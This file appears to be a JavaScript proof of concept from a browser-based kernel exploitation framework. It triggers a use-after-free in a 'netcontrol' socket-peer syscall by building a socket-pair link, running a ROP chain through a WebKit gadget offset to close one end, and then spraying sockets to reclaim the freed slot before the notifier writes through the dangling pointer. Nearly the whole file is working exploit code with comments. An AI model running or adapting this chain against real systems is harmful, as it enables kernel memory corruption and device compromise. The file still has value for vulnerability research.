// probe100 — deterministic netcontrol peer UAF (cmd 0x20000024).
//
// cmd 0x24 links two sockets through so_peer (+0x448) and then drops both
// fget references. sofree() has no +0x448 cleanup, so closing one end leaves
// the other end's peer pointer dangling. The notifier (cmd 0x10) follows that
// pointer with no reference and writes 0xa5 to peer+0x76 and locks peer+0xf0.
//
// This probe needs no race:
//   socketpair() writes its two fds into `pair` as [B, A] — exactly the
//   layout cmd 0x24 reads (u32 fd0, u32 fd1, int timeout).
//   link(B, A, -1) -> register A -> close B -> spray -> notify once.
//
// close(B) needs the kernel-assigned fd, which does not exist at plan-build
// time. The plan's fixed args cannot express it, so this uses a raw chain:
//   pop rdi, &pair ; mov edi,[rdi] ; close stub
// The `mov edi,[rdi]; ret` gadget is at WebKit RVA 0x25b5a51.
//
// If cmd 0x24/register returns 0, the notifier touched the freed/reclaimed
// peer. A panic is the strong signal; a clean return means the write landed
// without an immediately visible fault.
const P100_IFINDEX = 1;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const SOCKPAIR = b + 0x1cb00; // syscall 135
  const SOCK = b + 0x1bb10; // syscall 97
  const NLC = b + 0x1d570; // syscall 99
  const CLOSE = b + 0x1c500; // syscall 6
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi, dword [rdi]; ret

  const pair = m(16);
  write32(pair + 8, 0xffffffff); // timeout = -1: no callout, no flag clear
  const dummy = m(4);

  const calls = [];
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, pair], tag: 'sp' });
  calls.push({ address: NLC, args: [-1, 0x20000024, pair, 12], tag: 'link24' });
  calls.push({ address: NLC, args: [P100_IFINDEX, 0x20000003, pair + 4, 8], tag: 'regA' });
  // close(pair[0]) — the B end, now dangling from A+0x448.
  calls.push({ raw: [t.pop_rdi, pair, MOV_EDI, CLOSE], tag: 'closeB' });
  // Reclaim B's socket-zone slot with fresh sockets (first one most likely).
  for (let i = 1; i <= 4; i++) calls.push({ address: SOCK, args: [2, 1, 0], tag: 'spray' + i });
  // One notifier pass: walks A, follows A+0x448 into the freed/reclaimed peer.
  calls.push({ address: NLC, args: [P100_IFINDEX, 0x20000010, dummy, 4], tag: 'ntf' });
  // Release A so the slot table is not left pinned.
  calls.push({ address: NLC, args: [P100_IFINDEX, 0x20000007, pair + 4, 8], tag: 'relA' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [{ tag: 'pair', addr: pair, length: 16 }];
  return calls;
}
